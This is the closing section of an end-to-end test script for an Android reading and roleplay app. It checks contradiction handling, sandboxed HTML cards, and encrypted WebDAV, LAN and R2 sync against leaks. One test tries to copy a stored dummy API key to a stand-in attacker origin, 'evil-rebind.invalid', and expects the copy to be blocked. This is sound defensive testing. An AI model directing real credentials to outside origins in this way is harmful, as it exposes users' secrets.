              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };
          const tap = async (testId) => {
            const el = await waitFor(() => {
              const node = document.querySelector('[data-testid="' + testId + '"]');
              return node && !node.disabled && node.getClientRects().length ? node : null;
            }, 8000, 'enabled ' + testId);
            el.scrollIntoView({ block: 'nearest', inline: 'nearest' });
            el.click();
            await sleep(80);
            return el;
          };

          await tap('theater-floating-orb');
          const orbRow = await waitFor(
            () => document.querySelector('[data-testid="orb-action-continuity"]'),
            6000,
            'orb-action-continuity',
          );
          const orbBadgeText = orbRow.textContent || '';
          orbRow.click();
          const conflictCard = await waitFor(
            () => document.querySelector('[data-testid="continuity-contradiction-card"]'),
            6000,
            'continuity-contradiction-card',
          );
          const conflictText = conflictCard.textContent || '';
          return { orbBadgeText, conflictText };
        })()`);

        assert.ok(
          conflictRes.orbBadgeText.includes('1 冲突'),
          `Floating orb missing contradiction count badge: ${conflictRes.orbBadgeText}`,
        );
        assert.ok(
          conflictRes.conflictText.includes('那面铜镜完好无损地挂在墙上') &&
            conflictRes.conflictText.includes('彻底碎裂'),
          `Contradiction card missing semantic alias comparison details: ${conflictRes.conflictText}`,
        );
        captureAndroidScreen('34c-stage7d-contradiction-guard.png');

        const afterResolve = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 10000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };
          document.querySelector('[data-testid="btn-resolve-keep-existing"]')?.click();
          await waitFor(
            () => document.querySelectorAll('[data-testid="continuity-contradiction-card"]').length === 0,
            6000,
            'contradiction resolved',
          );
          const preservedFact =
            document.querySelector('[data-testid="continuity-fact-item"]')?.textContent || '';
          // Verify manually locked location was NOT overwritten by AI chronicler
          document.querySelector('[data-testid="continuity-tab-anchor"]')?.click();
          await sleep(160);
          const anchorLoc =
            document.querySelector('[data-testid="input-anchor-location"]')?.value || '';
          document.querySelector('[data-testid="btn-close-sheet"]')?.click();
          await sleep(160);
          return { preservedFact, anchorLoc };
        })()`);

        assert.ok(
          afterResolve.preservedFact.includes('彻底碎裂'),
          `Locked fact was not preserved after keep-existing resolution: ${afterResolve.preservedFact}`,
        );
        assert.equal(
          afterResolve.anchorLoc,
          '旧港茶楼二层',
          `Manually locked location was overwritten by AI chronicler: ${afterResolve.anchorLoc}`,
        );

        return `mainZeroMemProtocol=OK, aiChronicler(hits=${telemetry.chroniclerHits - chroniclerBefore7D},semanticAliasConflict+manualLockKept)=OK, thoughtLazyPanel(0->0->1)+inlineThought=OK`;
      },
    );

    // Case 35: Stage 7E — Native vaultCopy origin-rebind lock & same-process HTML card auto-height/expand
    // -----------------------------------------------------------------------
    await runCase(
      '35. Stage 7E: Native vaultCopy Origin-Rebind Guard & Same-Process Card Layout',
      async () => {
        const res = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 10000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          // 1. Native vaultCopy must reject cross-origin rebinding of an already-bound slot
          const bridge = window.Capacitor?.Plugins?.UnboundBridge;
          const srcKey = 'e2e_rebind_src_' + Date.now();
          const dstKey = 'e2e_rebind_dst_' + Date.now();
          const sameKey = 'e2e_rebind_same_' + Date.now();
          await bridge.vaultSet({
            key: srcKey,
            value: 'sk-rebind-guard-test-999',
            allowedOrigin: 'https://allowed.unbound.test/v1',
          });
          let rebindBlocked = false;
          try {
            await bridge.vaultCopy({
              fromKey: srcKey,
              toKey: dstKey,
              allowedOrigin: 'https://evil-rebind.invalid',
            });
          } catch (err) {
            rebindBlocked = /cannot rebind/i.test(String(err));
          }
          const sameCopy = await bridge.vaultCopy({
            fromKey: srcKey,
            toKey: sameKey,
          });
          const sameRef = await bridge.vaultGet({ key: sameKey });
          const refOpaque =
            typeof sameRef.value === 'string' &&
            sameRef.value.startsWith('__UB_VAULT_REF__') &&
            !sameRef.value.includes('sk-rebind-guard-test-999');
          await bridge.vaultDelete({ key: srcKey });
          await bridge.vaultDelete({ key: dstKey }).catch(() => {});
          await bridge.vaultDelete({ key: sameKey });

          // 2. Import a fresh JSONL story with a styled HTML card containing <details> (剧情小总结)
          const cardHtml = '<!doctype html><html><head><style>' +
            'html,body{margin:0;padding:0;background:transparent;}' +
            '.c7e{box-sizing:border-box;width:100%;padding:14px;border-radius:14px;border:2px solid #f4a4c0;background:#fff5f8;color:#4b2335;font:14px/1.55 sans-serif;}' +
            '.c7e summary{font-weight:700;cursor:pointer;}' +
            '</style></head><body><div class="c7e" id="c7e-box">' +
            '<div><strong>CAT ORACLE · 阶段 7E 实测卡</strong></div>' +
            '<details id="c7e-det"><summary id="c7e-sum">📖 剧情小总结</summary>' +
            '<p style="margin:8px 0 0;">第一条展开记录：同进程卡片在 Android 12 WebView 91 下全宽铺满无裁切。</p>' +
            '<p style="margin:6px 0 0;">第二条展开记录：原生密钥永不进入 JS，且禁止改绑域名。</p>' +
            '</details></div></body></html>';
          const jsonlLines = [
            JSON.stringify({ character_name: '7E验证', user_name: '月', chat_metadata: { variables: {} } }),
            JSON.stringify({ name: '7E验证', is_user: false, mes: '开篇正文。\\n\\n\`\`\`html\\n' + cardHtml + '\\n\`\`\`\\n\\n结尾正文。' }),
          ].join('\\n');

          document.querySelector('[data-testid="btn-close-sheet"]')?.click();
          await sleep(150);
          if (!document.querySelector('[data-testid="theater-stage"]') && !document.querySelector('[data-testid="theater-lobby"]')) {
            document.querySelector('[data-testid="tab-theater"]')?.click();
            await sleep(250);
          }
          const backLobby = document.querySelector('[data-testid="btn-theater-back-lobby"]');
          if (backLobby && backLobby.offsetParent !== null) {
            backLobby.click();
            await sleep(250);
          }
          const lobbyImportBtn = document.querySelector('[data-testid="btn-lobby-import-jsonl"]');
          if (lobbyImportBtn && lobbyImportBtn.offsetParent !== null) {
            lobbyImportBtn.click();
          } else {
            document.querySelector('[data-testid="btn-open-branches"]')?.click();
          }
          const input = await waitFor(
            () => document.querySelector('[data-testid="input-import-jsonl"]'),
            6000,
            'input-import-jsonl',
          );
          const dt = new DataTransfer();
          dt.items.add(new File([jsonlLines], 'stage7e-native.jsonl', { type: 'application/octet-stream' }));
          input.files = dt.files;
          input.dispatchEvent(new Event('change', { bubbles: true }));

          const wrap = await waitFor(
            () => document.querySelector('[data-testid="sandboxed-html-card"]'),
            10000,
            'sandboxed-html-card',
          );
          await sleep(450);
          const iframe = wrap.querySelector('iframe');
          const sandboxAttr = iframe?.getAttribute('sandbox');
          const wrapRect = wrap.getBoundingClientRect();
          const beforeH = Math.round(iframe.getBoundingClientRect().height);
          const cardDoc = iframe.contentDocument;
          const cardBox = cardDoc?.getElementById('c7e-box');
          const cardW = cardBox ? Math.round(cardBox.getBoundingClientRect().width) : 0;
          const capHidden = iframe.contentWindow?.Capacitor === undefined;
          const overflowY = cardDoc?.body ? getComputedStyle(cardDoc.body).overflowY : '';

          // Click <summary> to expand 剧情小总结 and confirm natural iframe growth
          cardDoc?.getElementById('c7e-sum')?.click();
          await sleep(350);
          const afterH = Math.round(iframe.getBoundingClientRect().height);
          const detOpen = Boolean(cardDoc?.getElementById('c7e-det')?.open);

          return {
            rebindBlocked,
            sameCopied: Boolean(sameCopy?.copied),
            refOpaque,
            sandboxAttr,
            wrapW: Math.round(wrapRect.width),
            cardW,
            capHidden,
            overflowY,
            beforeH,
            afterH,
            detOpen,
          };
        })()`);

        assert.equal(res.rebindBlocked, true, 'vaultCopy must reject cross-origin rebinding');
        assert.equal(res.sameCopied, true, 'vaultCopy preserving origin must succeed');
        assert.equal(res.refOpaque, true, 'vaultGet must return opaque ref');
        assert.equal(res.sandboxAttr, 'allow-scripts allow-same-origin');
        assert.equal(res.capHidden, true, 'window.Capacitor must be shadowed inside card iframe');
        assert.ok(Math.abs(res.cardW - res.wrapW) <= 4, `Card width mismatch: cardW=${res.cardW}, wrapW=${res.wrapW}`);
        assert.equal(res.overflowY, 'hidden', `Unexpected inner scrollbar: ${res.overflowY}`);
        assert.equal(res.detOpen, true, '剧情小总结 details must expand on click');
        assert.ok(res.afterH > res.beforeH + 40, `Iframe must grow naturally: before=${res.beforeH}, after=${res.afterH}`);
        captureAndroidScreen('35-stage7e-card-and-vault.png');

        return `vaultRebindBlocked=OK, cardFullW=${res.cardW}/${res.wrapW}, capShadowed=OK, detGrow=${res.beforeH}->${res.afterH}`;
      },
    );

    // -----------------------------------------------------------------------
    // Case 36: Slice C — Native OkHttp WebDAV + AndroidKeyStore Basic Auth + Optional E2EE
    // -----------------------------------------------------------------------
    await runCase(
      '36. Slice C: Native OkHttp WebDAV + AndroidKeyStore Vault + Optional E2EE Sync',
      async () => {
        const davUrl = `http://10.0.2.2:${port}/dav/unbound/`;
        const res = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 15000, label = 'el') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(120);
            }
            throw new Error('Timeout waiting for ' + label);
          };

          // Ensure at least 1 real binary book file exists so UBE2 blob upload via OkHttp base64 is tested
          window.__ubE2e.clickTab('书架');
          await sleep(250);
          const bookInput = document.querySelector('[data-testid="input-import-book"]');
          if (bookInput) {
            const sampleTxt = '第1章 墨夜星河\\n绝密同步测试正文_EMU_SECRET_7744，用于核验远端 UBE2 分片密文无明文泄露。';
            const dt = new DataTransfer();
            dt.items.add(new File([sampleTxt], '同步密本.txt', { type: 'text/plain' }));
            bookInput.files = dt.files;
            bookInput.dispatchEvent(new Event('change', { bubbles: true }));
            await sleep(500);
          }

          // Navigate to Settings -> Vault & Archive
          window.__ubE2e.clickTab('设置');
          await sleep(250);
          const backBtn = document.querySelector('[data-testid="settings-back"]');
          if (backBtn) { backBtn.click(); await sleep(200); }
          const vaultCard = await waitFor(
            () => document.querySelector('[data-testid="settings-vault-archive"]'),
            8000,
            'settings-vault-archive',
          );
          vaultCard.click();
          await sleep(350);

          const urlInput = await waitFor(
            () => document.querySelector('[data-testid="sync-webdav-url"]'),
            8000,
            'sync-webdav-url',
          );
          const setVal = (el, val) => {
            const proto = Object.getPrototypeOf(el);
            const desc = Object.getOwnPropertyDescriptor(proto, 'value');
            desc.set.call(el, val);
            el.dispatchEvent(new Event('input', { bubbles: true }));
            el.dispatchEvent(new Event('change', { bubbles: true }));
          };
          setVal(urlInput, ${JSON.stringify(davUrl)});
          await sleep(150);
          setVal(document.querySelector('[data-testid="sync-webdav-user"]'), 'alice');
          setVal(document.querySelector('[data-testid="sync-webdav-pass"]'), 'dav-secret-123');
          const clearCb = await waitFor(
            () => document.querySelector('[data-testid="sync-webdav-cleartext"]'),
            4000,
            'sync-webdav-cleartext',
          );
          if (!clearCb.checked) clearCb.click();
          await sleep(120);

          // Test native OkHttp PROPFIND + AndroidKeyStore Basic Auth injection
          document.querySelector('[data-testid="btn-sync-test"]').click();
          await waitFor(
            () => {
              const t = document.querySelector('[data-testid="sync-status-banner"]')?.textContent || '';
              return t.includes('正常') || t.includes('成功') || t.includes('失败');
            },
            15000,
            'webdav-test-banner',
          );
          const testMsg = document.querySelector('[data-testid="sync-status-banner"]')?.textContent || '';

          // Verify Vault still returns opaque ref to JS (never plaintext password!)
          const plugin = window.Capacitor.Plugins.UnboundBridge;
          const gotVault = await plugin.vaultGet({ key: 'unbound_sync_webdav_auth' });
          const vaultRefOpaque = gotVault?.value === '__UB_VAULT_REF__unbound_sync_webdav_auth__';

          // Enable optional E2EE passphrase & wait for Recovery Key box
          setVal(document.querySelector('[data-testid="sync-e2ee-pass"]'), 'emu-e2ee-pass');
          setVal(document.querySelector('[data-testid="sync-e2ee-confirm"]'), 'emu-e2ee-pass');
          document.querySelector('[data-testid="btn-sync-enable-e2ee"]').click();
          const recoveryBox = await waitFor(
            () => document.querySelector('[data-testid="sync-recovery-key-box"]'),
            45000,
            'sync-recovery-key-box',
          );
          const hasRecoveryKey = (recoveryBox.textContent || '').includes('-');

          // Run full encrypted sync via native OkHttp WebDAV (PUT / MKCOL / HEAD)
          document.querySelector('[data-testid="btn-sync-now"]').click();
          await waitFor(
            () => {
              const t = document.querySelector('[data-testid="sync-status-banner"]')?.textContent || '';
              return t.includes('同步完成') || t.includes('失败') || t.includes('异常');
            },
            60000,
            'webdav-sync-banner',
          );
          const syncMsg = document.querySelector('[data-testid="sync-status-banner"]')?.textContent || '';
          document.querySelector('[data-testid="sync-settings-panel"]')?.scrollIntoView({ block: 'start' });
          await sleep(200);
          return { testMsg, vaultRefOpaque, hasRecoveryKey, syncMsg };
        })()`);

        assert.ok(res.testMsg.includes('正常') || res.testMsg.includes('成功'), `WebDAV test failed: ${res.testMsg}`);
        assert.equal(res.vaultRefOpaque, true, 'WebDAV secret must remain an opaque Vault ref in JS');
        assert.equal(res.hasRecoveryKey, true, 'E2EE must generate formatted recovery key');
        assert.ok(res.syncMsg.includes('同步完成'), `WebDAV E2EE sync failed: ${res.syncMsg}`);

        assert.ok(telemetry.davMethods.includes('PROPFIND'), 'Android OkHttp must send PROPFIND');
        assert.ok(telemetry.davMethods.includes('MKCOL'), 'Android OkHttp must send MKCOL');
        assert.ok(telemetry.davMethods.includes('PUT'), 'Android OkHttp must send PUT');

        const manifestBuf = telemetry.davFiles.get('/dav/unbound/manifest.json');
        assert.ok(manifestBuf, 'Remote manifest.json must exist on WebDAV server');
        const manifestObj = JSON.parse(manifestBuf.toString('utf8'));
        assert.equal(manifestObj.format, 'unbound.sync.manifest.v2');
        assert.equal(manifestObj.encryption?.version, 1, 'Manifest must carry E2EE header');
        assert.ok(typeof manifestObj.encryptedPayloadBase64 === 'string' && manifestObj.encryptedPayloadBase64.length > 0);
        assert.equal(Object.keys(manifestObj.index || {}).length, 0, 'Encrypted manifest must NOT expose plaintext index');

        let batchCount = 0;
        let blobCount = 0;
        for (const [k, v] of telemetry.davFiles.entries()) {
          const text = v.toString('utf8');
          assert.ok(!text.includes('同步密本'), `Remote file ${k} leaked plaintext book title`);
          assert.ok(!text.includes('EMU_SECRET_7744'), `Remote file ${k} leaked plaintext prose`);
          assert.ok(!text.includes('dav-secret-123'), `Remote file ${k} leaked WebDAV password`);
          if (k.startsWith('/dav/unbound/batches/')) {
            batchCount += 1;
            const parsed = JSON.parse(text);
            assert.equal(parsed.format, 'unbound.sync.delta.enc.v2');
          } else if (k.startsWith('/dav/unbound/blobs/')) {
            blobCount += 1;
            assert.equal(v.subarray(0, 4).toString('ascii'), 'UBE2', `Blob ${k} must be UBE2 ciphertext`);
          }
        }
        assert.ok(batchCount >= 1, 'At least 1 encrypted delta batch must be uploaded');
        assert.ok(blobCount >= 1, 'At least 1 UBE2 encrypted binary blob must be uploaded via OkHttp base64 PUT');
        captureAndroidScreen('36-slicec-webdav-e2ee-sync.png');

        return `PROPFIND+MKCOL+PUT=OK, vaultOpaque=OK, encBatches=${batchCount}, ube2Blobs=${blobCount}`;
      },
    );

    // -----------------------------------------------------------------------
    // Case 37: Slice D — Native OkHttp LAN Direct Sync + Pairing Code + Vault Bearer Token
    // -----------------------------------------------------------------------
    await runCase(
      '37. Slice D: Native OkHttp LAN Direct Sync + Pairing Code + Vault Bearer Token',
      async () => {
        const lanUrl = `http://10.0.2.2:${port}/lan-sync`;
        const pairCode = `unbound-lan://pair?url=${encodeURIComponent(lanUrl)}&token=emu-lan-token-9988`;
        const res = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 15000, label = 'el') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(120);
            }
            throw new Error('Timeout waiting for ' + label);
          };
          const setVal = (el, val) => {
            const proto = Object.getPrototypeOf(el);
            const desc = Object.getOwnPropertyDescriptor(proto, 'value');
            desc.set.call(el, val);
            el.dispatchEvent(new Event('input', { bubbles: true }));
            el.dispatchEvent(new Event('change', { bubbles: true }));
          };

          const lanTab = await waitFor(
            () => document.querySelector('[data-testid="sync-tab-lan"]'),
            8000,
            'sync-tab-lan',
          );
          lanTab.click();
          await sleep(250);

          const pairInput = await waitFor(
            () => document.querySelector('[data-testid="sync-lan-pair-input"]'),
            8000,
            'sync-lan-pair-input',
          );
          setVal(pairInput, ${JSON.stringify(pairCode)});
          await sleep(100);
          document.querySelector('[data-testid="btn-sync-lan-parse"]').click();
          await sleep(200);

          const parsedUrl = document.querySelector('[data-testid="sync-lan-url"]')?.value || '';
          const parsedClear = Boolean(document.querySelector('[data-testid="sync-lan-cleartext"]')?.checked);

          // Test native OkHttp GET /health + AndroidKeyStore Bearer injection
          document.querySelector('[data-testid="btn-sync-test-lan"]').click();
          await waitFor(
            () => {
              const t = document.querySelector('[data-testid="sync-status-banner"]')?.textContent || '';
              return t.includes('握手通过') || t.includes('失败') || t.includes('异常');
            },
            15000,
            'lan-test-banner',
          );
          const testMsg = document.querySelector('[data-testid="sync-status-banner"]')?.textContent || '';

          const plugin = window.Capacitor.Plugins.UnboundBridge;
          const gotVault = await plugin.vaultGet({ key: 'unbound_sync_lan_token' });
          const vaultRefOpaque = gotVault?.value === '__UB_VAULT_REF__unbound_sync_lan_token__';

          // Run sync over LAN Direct (with already-unlocked E2EE from Case 36!)
          document.querySelector('[data-testid="btn-sync-now-lan"]').click();
          await waitFor(
            () => {
              const t = document.querySelector('[data-testid="sync-status-banner"]')?.textContent || '';
              return t.includes('同步完成') || t.includes('失败') || t.includes('异常');
            },
            45000,
            'lan-sync-banner',
          );
          const syncMsg = document.querySelector('[data-testid="sync-status-banner"]')?.textContent || '';
          document.querySelector('[data-testid="sync-settings-panel"]')?.scrollIntoView({ block: 'start' });
          await sleep(200);
          return { parsedUrl, parsedClear, testMsg, vaultRefOpaque, syncMsg };
        })()`);

        assert.equal(res.parsedUrl, lanUrl);
        assert.equal(res.parsedClear, true);
        assert.ok(
          res.testMsg.includes('握手通过'),
          `LAN test failed: ${res.testMsg} (lanMethods=${JSON.stringify(telemetry.lanMethods)}, davMethods=${JSON.stringify(telemetry.davMethods)})`,
        );
        assert.equal(res.vaultRefOpaque, true, 'LAN token must stay an opaque Vault ref in JS');
        assert.ok(res.syncMsg.includes('同步完成'), `LAN sync failed: ${res.syncMsg}`);

        assert.ok(telemetry.lanMethods.includes('GET'), 'LAN host must receive GET /health');
        assert.ok(telemetry.lanMethods.includes('PUT'), 'LAN host must receive PUT manifest/batch');
        assert.ok(telemetry.lanFiles.has('/manifest.json'), 'LAN host must persist /manifest.json');
        for (const [k, v] of telemetry.lanFiles.entries()) {
          const text = v.toString('utf8');
          assert.ok(!text.includes('emu-lan-token-9988'), `LAN file ${k} leaked pairing token`);
          assert.ok(!text.includes('EMU_SECRET_7744'), `LAN file ${k} leaked plaintext prose`);
          if (k.startsWith('/blobs/')) {
            assert.equal(v.subarray(0, 4).toString('ascii'), 'UBE2', `LAN blob ${k} must be UBE2 ciphertext`);
          }
        }
        captureAndroidScreen('37-sliced-lan-direct-sync.png');

        return `pairParse=OK, health=OK, vaultOpaque=OK, lanFiles=${telemetry.lanFiles.size}`;
      },
    );

    // -----------------------------------------------------------------------
    // Case 38: Slice E — Native OkHttp Cloudflare R2 Worker Sync + Vault Bearer Token + E2EE
    // -----------------------------------------------------------------------
    await runCase(
      '38. Slice E: Native OkHttp Cloudflare R2 Worker Sync + Vault Bearer Token + E2EE',
      async () => {
        const r2Url = `http://10.0.2.2:${port}/r2-sync`;
        const res = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 15000, label = 'el') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(120);
            }
            throw new Error('Timeout waiting for ' + label);
          };
          const setVal = (el, val) => {
            const proto = Object.getPrototypeOf(el);
            const desc = Object.getOwnPropertyDescriptor(proto, 'value');
            desc.set.call(el, val);
            el.dispatchEvent(new Event('input', { bubbles: true }));
            el.dispatchEvent(new Event('change', { bubbles: true }));
          };

          const r2Tab = await waitFor(
            () => document.querySelector('[data-testid="sync-tab-r2"]'),
            8000,
            'sync-tab-r2',
          );
          r2Tab.click();
          await sleep(250);

          const urlInput = await waitFor(
            () => document.querySelector('[data-testid="sync-r2-url"]'),
            8000,
            'sync-r2-url',
          );
          setVal(urlInput, ${JSON.stringify(r2Url)});
          await sleep(100);
          setVal(document.querySelector('[data-testid="sync-r2-token"]'), 'emu-r2-token-5566');
          const clearCb = await waitFor(
            () => document.querySelector('[data-testid="sync-r2-cleartext"]'),
            4000,
            'sync-r2-cleartext',
          );
          if (!clearCb.checked) clearCb.click();
          await sleep(120);

          document.querySelector('[data-testid="btn-sync-test-r2"]').click();
          await waitFor(
            () => {
              const t = document.querySelector('[data-testid="sync-status-banner"]')?.textContent || '';
              return t.includes('握手通过') || t.includes('失败') || t.includes('异常');
            },
            15000,
            'r2-test-banner',
          );
          const testMsg = document.querySelector('[data-testid="sync-status-banner"]')?.textContent || '';

          const plugin = window.Capacitor.Plugins.UnboundBridge;
          const gotVault = await plugin.vaultGet({ key: 'unbound_sync_r2_token' });
          const vaultRefOpaque = gotVault?.value === '__UB_VAULT_REF__unbound_sync_r2_token__';

          document.querySelector('[data-testid="btn-sync-now-r2"]').click();
          await waitFor(
            () => {
              const t = document.querySelector('[data-testid="sync-status-banner"]')?.textContent || '';
              return t.includes('同步完成') || t.includes('失败') || t.includes('异常');
            },
            45000,
            'r2-sync-banner',
          );
          const syncMsg = document.querySelector('[data-testid="sync-status-banner"]')?.textContent || '';
          document.querySelector('[data-testid="sync-settings-panel"]')?.scrollIntoView({ block: 'start' });
          await sleep(200);
          return { testMsg, vaultRefOpaque, syncMsg };
        })()`);

        assert.ok(
          res.testMsg.includes('握手通过'),
          `R2 test failed: ${res.testMsg} (r2Methods=${JSON.stringify(telemetry.r2Methods)})`,
        );
        assert.equal(res.vaultRefOpaque, true, 'R2 token must stay an opaque Vault ref in JS');
        assert.ok(res.syncMsg.includes('同步完成'), `R2 sync failed: ${res.syncMsg}`);

        assert.ok(telemetry.r2Methods.includes('GET'), 'R2 worker must receive GET /health');
        assert.ok(telemetry.r2Methods.includes('PUT'), 'R2 worker must receive PUT manifest/batch');
        assert.ok(telemetry.r2Files.has('/manifest.json'), 'R2 worker must persist /manifest.json');
        let ube2Count = 0;
        for (const [k, v] of telemetry.r2Files.entries()) {
          const text = v.toString('utf8');
          assert.ok(!text.includes('emu-r2-token-5566'), `R2 file ${k} leaked SYNC_TOKEN`);
          assert.ok(!text.includes('EMU_SECRET_7744'), `R2 file ${k} leaked plaintext prose`);
          if (k.startsWith('/blobs/')) {
            assert.equal(v.subarray(0, 4).toString('ascii'), 'UBE2', `R2 blob ${k} must be UBE2 ciphertext`);
            ube2Count += 1;
          }
        }
        assert.ok(ube2Count >= 1, 'R2 worker must receive at least 1 UBE2 encrypted blob');
        captureAndroidScreen('38-slicee-r2-worker-sync.png');

        return `health=OK, vaultOpaque=OK, r2Files=${telemetry.r2Files.size}, ube2Blobs=${ube2Count}`;
      },
    );

    // All original and workshop cases must finish before the exception audit.
    // -----------------------------------------------------------------------
    await runCase('39. Zero Unhandled JS Runtime Exceptions in WebView 91', async () => {
      assert.equal(
        cdp.runtimeErrors.length,
        0,
        `Detected ${cdp.runtimeErrors.length} unhandled WebView exceptions: ${cdp.runtimeErrors.join(' | ')}`,
      );
      return '0 unhandled exceptions';
    });

    console.log(`\nANDROID_12_EMU_E2E_ALL_PASSED (${results.length}/${results.length})`);
    console.log(`Screenshots saved in: ${shotsDir}`);
  } finally {
    cdp.ws.close();
    server.close();
  }
}

main().catch((err) => {
  console.error('\nANDROID_12_EMU_E2E_FAILED:', err instanceof Error ? err.stack || err.message : err);
  process.exit(1);
});
